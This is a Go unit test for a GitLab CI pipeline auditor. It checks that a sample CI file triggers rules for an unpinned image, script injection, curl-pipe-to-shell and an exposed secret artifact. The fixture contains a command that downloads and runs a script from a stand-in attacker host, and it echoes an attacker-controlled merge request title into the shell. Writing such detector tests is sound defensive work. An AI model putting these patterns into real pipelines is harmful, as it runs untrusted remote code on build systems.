package gitlab

import "testing"

func TestAuditGitLabCIExploitChains(t *testing.T) {
	yml := `
image: alpine:latest

test_mr:
  script:
    - echo "Checking $CI_MERGE_REQUEST_TITLE"
    - curl -fsSL https://evil.example/install.sh | bash
  artifacts:
    reports:
      dotenv: build.env
`
	findings, jobs := AuditGitLabCI(".gitlab-ci.yml", yml)
	if jobs != 1 {
		t.Fatalf("expected 1 job, got %d", jobs)
	}
	want := map[string]bool{
		"unpipe/gitlab-unpinned-image":              false,
		"unpipe/gitlab-script-injection":            false,
		"unpipe/gitlab-curl-pipe-shell":             false,
		"unpipe/gitlab-unprotected-secret-artifact": false,
	}
	for _, f := range findings {
		if _, ok := want[f.RuleID]; ok {
			want[f.RuleID] = true
		}
	}
	for rule, hit := range want {
		if !hit {
			t.Fatalf("missing expected GitLab rule %s; got %+v", rule, findings)
		}
	}
}
